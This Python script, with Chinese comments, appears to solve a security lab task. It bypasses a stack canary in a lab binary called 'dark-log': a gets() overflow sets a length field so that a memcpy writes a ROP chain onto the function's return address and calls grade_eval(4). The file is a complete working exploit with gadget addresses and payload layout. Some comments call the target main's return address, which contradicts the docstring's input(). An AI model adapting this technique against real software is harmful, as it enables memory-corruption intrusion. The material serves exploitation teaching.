#!/usr/bin/env python3
"""Task 4: 绕过 dark-log 的 Stack Protector（Canary），调用 grade_eval(4)。

dark-log 的 input() 栈帧（来自 objdump）：

    rbp-0x120 : struct log_frame f
                  +0x000  char expression[128]     <- gets() 的目标
                  +0x080  char logMsg[128]
                  +0x100  int  len                 <- 被初始化为 0
                  +0x108  char pad[8]
    rbp-0x008 : __stack_chk_guard 的副本（Canary）
    rbp+0x000 : 保存的 rbp
    rbp+0x008 : input() 的返回地址

Canary 本身的校验很严格（0x4017df 处和 fs:0x28 比对），但它只在函数 **返回前**
检查；而 input() 在返回前还会执行一句"合法"的拷贝：

    memcpy(f.logMsg + f.len, f.expression, sizeof(f.expression));

这里 f.len 和 f.expression 都在 gets() 的可写范围内，于是可以用它做一次
"绕过 Canary 的任意地址写"：

  1. gets() 只写到偏移 0x100 处（把 len 改成 0xa8 = 168），Canary 一个字节都不碰；
  2. 让 memcpy 的目的地址 = logMsg + 168 = rbp + 0x08，正好是 **input() 自己的
     返回地址**，而它位于 Canary（rbp-0x08）的高地址方向；128 字节的拷贝从这里
     向上写，完全不会碰到 Canary；
  3. input() 的 Canary 校验通过 -> leave; ret 取到的就是被 memcpy 写进去的
     ROP 链，控制流再也不会回到 main。

payload 的布局因此是"两份"的：
    [0x000 - 0x07f]  ROP 链（会被 memcpy 拷到 input 的返回地址上）
    [0x080 - 0x0ff]  填充（落到 logMsg）
    [0x100 - 0x103]  f.len = 168
共 260 字节；gets() 补的 '\0' 落在 pad 上，不会碰 Canary。

ROP 链（dark-log 的 gadget 与 dark-calc-nx 同款，只是地址不同）：

    0x4018a4 (ret)          <- 栈对齐垫片
    0x4018a3 (pop rdi;ret)
    0x0000000000000004
    0x401677 (grade_eval)   <- grade_eval(4)

dark-log 没有导入 exit，所以 grade_eval 打印并 fflush 之后让它自然崩掉即可
（消息已经写到标准输出）。
"""

import struct
import sys


def p64(value: int) -> bytes:
    return struct.pack("<Q", value)


def p32(value: int) -> bytes:
    return struct.pack("<I", value)


RET = 0x4018A4          # ret
POP_RDI = 0x4018A3      # pop rdi ; ret
GRADE_EVAL = 0x401677   # void grade_eval(int grade)

# logMsg 到 input() 的返回地址的距离：0x80 (logMsg -> rbp) + 0x08 (rbp -> rbp+8)
LEN_TO_MAIN_RET = 0xA8

rop = b""
rop += p64(RET)             # 栈对齐垫片
rop += p64(POP_RDI)         # rdi = 4
rop += p64(4)
rop += p64(GRADE_EVAL)      # grade_eval(4)

payload = b""
payload += rop.ljust(0x80, b"C")    # 0x000 - 0x07f：被 memcpy 搬到 main 的返回地址
payload += b"D" * 0x80              # 0x080 - 0x0ff：落到 logMsg，随便填
payload += p32(LEN_TO_MAIN_RET)     # 0x100 - 0x103：f.len = 168

assert len(payload) == 0x104 == 260, len(payload)
sys.stdout.buffer.write(payload)
